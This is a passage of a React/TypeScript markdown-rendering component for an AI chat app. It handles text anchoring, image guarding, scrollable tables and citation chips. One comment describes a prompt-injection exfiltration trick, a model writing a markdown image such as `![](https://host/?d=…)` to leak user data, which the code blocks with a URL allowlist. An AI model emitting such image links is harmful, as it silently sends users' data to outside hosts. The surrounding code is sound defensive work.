          ? NodeFilter.FILTER_REJECT
          : NodeFilter.FILTER_SKIP
        : NodeFilter.FILTER_ACCEPT,
  });
  const segments: AnchoredTextSegment[] = [];
  let text = "";
  for (let node = walker.nextNode(); node; node = walker.nextNode()) {
    const textNode = node as Text;
    segments.push({ node: textNode, start: text.length });
    text += textNode.data;
  }
  return { text, segments };
}

/** A DOM Range over `[start, end)` of the string `readAnchoredText` returned. */
export function rangeFromAnchoredText(
  segments: readonly AnchoredTextSegment[],
  start: number,
  end: number
): Range | null {
  const point = (index: number) => {
    // `<=` on the far edge so a boundary between two text nodes resolves to the
    // end of the first rather than to nothing at all.
    const seg = segments.find((s) => index >= s.start && index <= s.start + s.node.data.length);
    return seg ? { node: seg.node, offset: index - seg.start } : null;
  };
  const from = point(start);
  const to = point(end);
  if (!from || !to) return null;
  const range = document.createRange();
  range.setStart(from.node, from.offset);
  range.setEnd(to.node, to.offset);
  return range;
}

/*
 * ---- Images -----------------------------------------------------------------
 * A markdown image is a request the reader's browser sends as soon as the
 * answer renders, so a model steered by a page it read could send the user's
 * data to any host just by writing `![](https://host/?d=…)`. With
 * `allowedImageUrls`, a remote image loads only when it is one of the URLs the
 * turn already had (its sources, its tools' pages, its attachments) or Juno's
 * own; anything else is a link chip that loads nothing until it is clicked.
 * The decision is `imageDecision` (src/lib/web/image-policy.ts).
 *
 * WITHOUT the prop nothing changes: the canvas, shared transcripts and
 * artifacts, Work, the compare pane and every other caller render images
 * exactly as before (SPEC §12.1 shim table).
 */
/*
 * Juno's own origin, from the build-time app URL rather than `window.location`,
 * so the server render and the client's first render make the same decision
 * (a relative `src` is same-origin on both without it).
 */
const APP_ORIGIN = (() => {
  try {
    return process.env.NEXT_PUBLIC_APP_URL ? new URL(process.env.NEXT_PUBLIC_APP_URL).origin : null;
  } catch {
    return null;
  }
})();

/**
 * An image that leaves cleanly when its URL is dead. Models sometimes write
 * image links that do not exist (an invented Unsplash id); the browser then
 * drew a blank or broken box in the middle of the document. A failed load now
 * removes the picture and keeps its description as a quiet caption.
 */
function FailSafeImage({ src, alt, title }: { src?: string; alt: string; title?: string }) {
  const [failed, setFailed] = React.useState(false);
  const ref = React.useRef<HTMLImageElement>(null);
  // A load that failed before hydration never fires onError on our handler.
  React.useEffect(() => {
    const img = ref.current;
    if (img?.complete && img.naturalWidth === 0) setFailed(true);
  }, [src]);
  if (failed) return alt ? <span className="text-caption text-muted-foreground">{alt}</span> : null;
  return <img ref={ref} src={src} alt={alt} title={title} onError={() => setFailed(true)} />;
}

function GuardedImage({
  src,
  alt,
  title,
  allowedKeys,
}: {
  src?: string;
  alt?: string;
  title?: string;
  allowedKeys: ReadonlySet<string>;
}) {
  const decision = imageDecision(src, allowedKeys, APP_ORIGIN);
  if (decision.kind === "render") return <FailSafeImage src={src} alt={alt ?? ""} title={title} />;
  if (decision.kind === "drop") return alt ? <span>{alt}</span> : null;
  return (
    <a
      href={decision.href}
      target="_blank"
      rel="noopener noreferrer nofollow"
      referrerPolicy="no-referrer"
      title={alt || undefined}
      data-image-link=""
      className="inline-flex max-w-full items-center gap-1 rounded-control border border-border/60 bg-muted/40 px-1.5 py-0.5 align-baseline text-[0.85em] text-muted-foreground no-underline hover:text-foreground"
    >
      <PhraseWithArgs spec={{ parts: [{ phrase: MARKDOWN_COPY.imageFrom }, { kind: "domain", value: decision.host }] }} />
    </a>
  );
}

/**
 * A table's own sideways scroller.
 *
 * Wide tables scroll inside this box instead of stretching the message column
 * past the viewport on phones. Under 640px the label column (sticky,
 * globals.css) holds about twenty characters before it wraps, capped at half
 * the screen: the table already scrolls there, and at 14ch a label stacked
 * three lines tall ("Support bot, / 40k-token / handbook") beside a
 * single-line row of figures.
 *
 * A box that scrolls has to be reachable without a pointer, or a keyboard user
 * can never read its right-hand columns (WCAG 2.1.1; axe
 * scrollable-region-focusable). So while the table is wider than the box, the
 * box is a named region in the tab order and the arrow keys scroll it; its
 * focus ring is the global keyboard ring (globals.css `:focus-visible`, shown
 * only for keyboard focus), outside the edge: drawn inside, the sticky label
 * column painted over its left side. A table that fits stays out of the tab
 * order: a stop that does nothing is noise.
 */
function ScrollTable({ children }: { children: React.ReactNode }) {
  const ref = React.useRef<HTMLDivElement>(null);
  const [scrolls, setScrolls] = React.useState(false);
  const label = usePhrase(MARKDOWN_COPY.tableRegion);
  React.useEffect(() => {
    const box = ref.current;
    if (!box) return;
    const measure = () => setScrolls(box.scrollWidth > box.clientWidth + 1);
    measure();
    if (typeof ResizeObserver === "undefined") return;
    const observer = new ResizeObserver(measure);
    observer.observe(box);
    if (box.firstElementChild) observer.observe(box.firstElementChild);
    return () => observer.disconnect();
  }, []);
  return (
    <div
      ref={ref}
      data-table-scroll=""
      tabIndex={scrolls ? 0 : undefined}
      role={scrolls ? "region" : undefined}
      aria-label={scrolls ? label : undefined}
      className="overflow-x-auto rounded-xs max-sm:[&_td:first-child]:min-w-[min(20ch,48vw)]"
    >
      {children}
    </div>
  );
}

/** One parsed block. Memoized so streamed chunks only re-render the final block. */
const MarkdownBlock = React.memo(function MarkdownBlock({
  content,
  offset,
  sources,
  allowedImageKeys: imageKeys,
  renderCitation,
}: {
  content: string;
  /** Where this block starts in the message, for the source-offset attributes. */
  offset: number;
  sources?: ClientSource[];
  /** Present only when the caller passed `allowedImageUrls`. */
  allowedImageKeys?: ReadonlySet<string>;
  renderCitation?: (index: number, children: React.ReactNode) => React.ReactNode;
}) {
  // Positional [n] resolution is licensed ONLY by the numbered-corpus contract,
  // which deep research marks with `cited`. It flags every source it supplies, so
  // this is all-or-nothing per message: either the model was given the numbered
  // list, or brackets in its prose mean nothing and must stay literal text.
  const sourceCount = sources?.some((s) => s.cited) ? sources.length : 0;
  const remarkPlugins = React.useMemo<Options["remarkPlugins"]>(
    () => (sourceCount > 0 ? [...REMARK_PLUGINS, remarkCitations(sourceCount)] : REMARK_PLUGINS),
    [sourceCount],
  );
  // Whichever of highlight/KaTeX this block's own text asks for, once the
  // chunk has landed — see markdown-plugins.ts.
  const contentPlugins = useContentPlugins(content);
  // The offset stamp is indifferent to highlight and KaTeX: it only ever
  // touches nodes carrying a parse position, and everything those two plugins
  // invent has none. It stays LAST for that reason.
  const rehypePlugins = React.useMemo<Options["rehypePlugins"]>(
    () => [...contentPlugins, rehypeMarkHeadings, rehypeSourceOffsets(offset)],
    [contentPlugins, offset],
  );
  const components = React.useMemo<Components>(
    () => ({
      // `#` → h3 and downward, so no heading the model writes can outrank the
      // conversation title or sit level with the turn markers. See the module.
      ...DEMOTED_HEADINGS,
      // Stable across the stream's end: see StreamingContext.
      pre: CodeBlock as Components["pre"],
      // Wide tables scroll inside their own box, which a keyboard can reach
      // while it scrolls (ScrollTable).
      table: ({ node: _node, ...props }) => (
        <ScrollTable>
          <table {...props} />
        </ScrollTable>
      ),
      td: ({ node: _node, children, ...props }) => <td {...props}>{tightLeadingSign(children)}</td>,
      a: ({ children, node: _node, ...props }) => (
        <a {...props} target="_blank" rel="noopener noreferrer">
          {children}
        </a>
      ),
      // Only remarkCitations emits `data-cite`; every other span here (KaTeX
      // emits a great many) falls straight through untouched.
      span: ({ node: _node, ...props }) => {
        const cite = (props as Record<string, string | undefined>)[CITATION_ATTR];
        const source = cite ? sources?.[Number(cite) - 1] : undefined;
        if (!source) return <span {...props} />;
        // The wrapper keeps the marker in the DOM. SourceChip renders its index
        // as a digit and does not forward unknown props, so without something
        // carrying `data-cite` out here a chip is indistinguishable from prose
        // when a block's text is read back — and "…rose sharply[3]." comes back
        // as "…rose sharply3.", which matches no claim the audit extracted.
        const chip = <SourceChip source={source} index={Number(cite)} />;
        return (
          <span {...{ [CITATION_ATTR]: cite }}>{renderCitation ? renderCitation(Number(cite), chip) : chip}</span>
        );
      },
      ...(imageKeys
        ? {
            img: ({ node: _node, src, alt, title }) => (
              <GuardedImage
                src={typeof src === "string" ? src : undefined}
                alt={alt}
                title={title}
                allowedKeys={imageKeys}
              />
            ),
          }
        : {}),
    }),
    [sources, imageKeys, renderCitation],
  );
  return (
    <ReactMarkdown remarkPlugins={remarkPlugins} rehypePlugins={rehypePlugins} components={components}>
      {content}
    </ReactMarkdown>
  );
});

export const Markdown = React.memo(function Markdown({
  content,
  className,
  streaming,
  sources,
  writtenFiles,
  allowedImageUrls,
  renderCitation,
}: {
  content: string;
  className?: string;
  streaming?: boolean;
  /** Web-search / deep-research sources backing this message, in citation order. */
  sources?: ClientSource[];
  /** Paths this turn wrote (Code). A fence naming one folds to a single line. */
  writtenFiles?: ReadonlySet<string>;
  /**
   * When present, a remote image renders only if its URL is in this set (or it
   * is same-origin, or a `data:` image); any other becomes a link chip that
   * loads nothing. Absent keeps today's behaviour. See `GuardedImage`.
   */
  allowedImageUrls?: ReadonlySet<string>;
  /**
   * Wraps each rendered citation chip — the research report's hover card.
   * `index` is the 1-based marker; `children` is the default chip.
   */
  renderCitation?: (index: number, children: React.ReactNode) => React.ReactNode;
}) {
  // Split FIRST, normalise per block. Whole-document normalisation ran before
  // the split and cost the blocks their offsets: `\(` → `$` shortens the text,
  // so a block's position in the normalised string is not its position in the
  // message the claim offsets were measured against. Per-block is equivalent —
  // the transform is line-for-line, and splitIntoBlocks never cuts inside a
  // fence, so every block starts with fence state closed exactly as the whole
  // document did.
  const blocks = React.useMemo(
    () => splitIntoBlocks(content).map((block) => ({ ...block, text: normalizeMathDelimiters(protectCurrency(block.text)) })),
    [content],
  );
  const imageKeys = React.useMemo(
    () => (allowedImageUrls ? allowedImageKeys(allowedImageUrls) : undefined),
    [allowedImageUrls],
  );
  return (
    <StreamingContext.Provider value={!!streaming}>
    <WrittenFilesContext.Provider value={writtenFiles && writtenFiles.size > 0 ? writtenFiles : null}>
    <div className={cn("prose-juno", className)} data-streaming={streaming ? "true" : undefined} data-no-auto-translate>
      {blocks.map((block, i) => (
        <UnclosedFenceContext.Provider key={i} value={Boolean(streaming && block.unclosedFence)}>
          <MarkdownBlock
            content={streaming && i === blocks.length - 1 ? closeDangling(block.text) : block.text}
            offset={block.offset}
            sources={sources}
            allowedImageKeys={imageKeys}
            renderCitation={renderCitation}
          />
        </UnclosedFenceContext.Provider>
      ))}
    </div>
    </WrittenFilesContext.Provider>
    </StreamingContext.Provider>
  );
});
